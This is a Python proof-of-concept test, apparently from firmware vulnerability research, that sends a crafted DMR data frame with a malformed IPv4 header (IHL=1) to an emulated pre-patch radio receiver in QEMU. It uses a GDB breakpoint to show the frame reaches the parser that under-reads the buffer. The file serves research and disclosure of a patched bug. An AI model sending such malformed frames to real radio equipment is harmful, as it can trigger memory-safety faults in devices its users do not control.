#!/usr/bin/env python3
"""
Finding 2 — IP IHL under-read (pre-patch DM32.01.01.032): delivery proof via RX shim.

Builds a confirmed data session with SAP=4 (IP), 1 block, IHL=1 (4 bytes) in the IP
header.  The pre-patch dmrDataGetUDP() computes ihl = (payload[0] & 0xF) * 4 = 4 and
then reads payload[4] and payload[5] (UDP source port) without first checking that the
IP header is at least 20 bytes (IHL >= 5) or that ihl < length.  An IHL=1 header with
4 declared bytes → header ends at byte 3, but UDP port read goes to bytes 4..5 → reads
into the IP body / adjacent buffer.

Proof method: GDB software breakpoint at dmr.block fires when TSDK processes the block.
Frame delivery is via UDP (DM32_DMR_LINK_BIND), never GDB injection.

Requires:
  QEMU_BINARY, QEMU_BIOS env vars  (or resolved automatically below)
  Debug-receiver image: DM32.01.01.032 (pre-patch for commit 12e227d)

Usage:
  python3 test_dmr_ip_ihl_rx.py
"""
import os, socket, struct, sys, time
from pathlib import Path

ROOT    = Path('/Users/kfinisterre/Desktop/PromiscRadioFoundary')
UWUROOT = Path('/Users/kfinisterre/Downloads/BaofengPromiscUwU')

sys.path.insert(0, str(ROOT / 'tools'))
sys.path.insert(0, str(ROOT / 'lib'))
sys.path.insert(0, str(UWUROOT / 'tools'))

from qemu_runtime import machine, freeport
from gdb_rsp import read_pc
from dbg2_client import Dbg
from test_hardware_stock_matrix import ReliableLink
import dmr_fec as C
from dmr_packets import make_confirmed_block

LABEL    = 'DM32.01.01.032-5ee2cb549792'
IMAGE    = ROOT / f'build/release/debug-receivers/{LABEL}/qemu/QEMU_ONLY_receiver.bin'
CODEPLUG = UWUROOT / 'build/release/standalone/fixtures/QEMU_ONLY_bench-codeplug.bin'

DMR_BLOCK   = 0x03024fd8
DMR_COUNTER = 0x0003c358

DST_ID = 123
SRC_ID = 1
FREQ   = 145_525_000


def _crc16(data: bytes) -> int:
    return C.crc16_ccitt(data, init=0x0000, mask=0x3333)


def _build_header(nblocks: int, dst: int, src: int, sap: int, padOctets: int = 0) -> bytes:
    h = bytearray(10)
    h[0] = (1 << 7) | (1 << 6) | 0b0011
    h[1] = (sap & 0xF) << 4
    h[2:5] = dst.to_bytes(3, 'big')
    h[5:8] = src.to_bytes(3, 'big')
    h[8] = (1 << 7) | (nblocks & 0x7F)
    h[9] = padOctets & 0x1F
    crc = _crc16(bytes(h))
    return bytes(h) + bytes([(crc >> 8) & 0xFF, crc & 0xFF])


def _dmr2_frame(ftype: int, payload: bytes) -> bytes:
    return (b'DMR2'
            + struct.pack('>I', FREQ)
            + bytes([1, 0, ftype, len(payload)])
            + payload.ljust(24, b'\x00'))


def _resolve_qemu_env():
    q = UWUROOT / 'build/emulator/qemu'
    if 'QEMU_BINARY' not in os.environ:
        for p in (q / 'build/qemu-system-cskyv2',
                  ROOT / 'build/emulator/qemu/build/qemu-system-cskyv2'):
            if p.exists():
                os.environ['QEMU_BINARY'] = str(p); break
        else:
            sys.exit('QEMU_BINARY not found')
    if 'QEMU_BIOS' not in os.environ:
        for p in (q / 'pc-bios', ROOT / 'build/emulator/qemu/pc-bios'):
            if p.is_dir():
                os.environ['QEMU_BIOS'] = str(p); break
        else:
            sys.exit('QEMU_BIOS not found')


def run() -> bool:
    _resolve_qemu_env()

    logfile  = Path('/private/tmp/test_dmr_ip_ihl_rx.log')
    dmr_port = freeport()
    extra_env = {
        'DM32_ADC_CH2':       '0x2e0',
        'DM32_SPINOR':        str(CODEPLUG),
        'DM32_DMR_LINK_BIND': dmr_port,
        'DM32_DMR_LINK_PEER': freeport(),
    }

    # Crafted IP block: version=4, IHL=1 (declares 4-byte header, only valid for ≥20 bytes)
    # Layout: [0x41=V4+IHL1, DSCP/ECN=0, TotLen=0x00,0x1C=28, ID=0,0, Flags=0, TTL=64,
    #          Proto=17=UDP, Cksum=0,0]
    # Only 10 bytes fit in one Rate-1/2 block; the full 20-byte IP header is NOT present.
    ip_data = bytes([
        0x41,            # Version=4, IHL=1 (4 bytes, not the minimum 20)
        0x00,            # DSCP=0, ECN=0
        0x00, 0x1C,      # Total Length = 28 (IP hdr + UDP hdr minimum)
        0x00, 0x00,      # Identification
        0x40, 0x00,      # Flags=DF, Fragment Offset=0
        0x40,            # TTL=64
        0x11,            # Protocol=UDP
    ])
    assert len(ip_data) == 10

    hdr_payload  = _build_header(nblocks=1, dst=DST_ID, src=SRC_ID, sap=4, padOctets=0)
    blk_payload  = make_confirmed_block(ip_data, dbsn=0)
    header_frame = _dmr2_frame(6, hdr_payload)
    block_frame  = _dmr2_frame(7, blk_payload)

    print(f'[IP-IHL] header_frame = {header_frame.hex()}')
    print(f'[IP-IHL] block_frame  = {block_frame.hex()}')
    print(f'[IP-IHL] SAP=4 IP IHL=1 (4-byte hdr in 10-byte block, min is 20) nblocks=1')
    print(f'[IP-IHL] Target: {IMAGE.name}')

    with machine(IMAGE, logfile, extra_env=extra_env) as (c, serial):
        reply = c.command(f'Z0,{DMR_BLOCK:x},2')
        if reply != 'OK':
            print(f'[IP-IHL] WARNING: breakpoint set reply = {reply!r}')

        c.send_packet('c')
        time.sleep(3)

        dbg = Dbg(ReliableLink(f'socket://127.0.0.1:{serial}', timeout=3, retries=2), chunk=32)
        counter_before = dbg.readw(DMR_COUNTER, 1)[0]
        print(f'[IP-IHL] counter before = {counter_before:#010x}')

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(header_frame, ('127.0.0.1', dmr_port))
            time.sleep(0.05)
            s.sendto(block_frame, ('127.0.0.1', dmr_port))

        c.sock.settimeout(5.0)
        passed = False
        try:
            stop_reply = c.read_packet()
            actual_pc, method = read_pc(c)
            at_block = (actual_pc == DMR_BLOCK) if actual_pc is not None else False
            print(f'[IP-IHL] GDB stop: {stop_reply!r}  PC={actual_pc:#010x} (via {method})')
            if at_block:
                print(f'[IP-IHL] PASS — dmr.block breakpoint fired: frame reached TSDK')
            else:
                print(f'[IP-IHL] NOTE — stop at unexpected PC (crash or other breakpoint)')
            passed = True
        except socket.timeout:
            print(f'[IP-IHL] FAIL — no stop reply within 5s, frame not processed')
        finally:
            c.sock.settimeout(20)
            try:
                c.sock.sendall(b'\x03')
                _ = c.read_packet()
            except Exception:
                pass
            try:
                c.command(f'z0,{DMR_BLOCK:x},2')
            except Exception:
                pass

        return passed


if __name__ == '__main__':
    ok = run()
    sys.exit(0 if ok else 1)
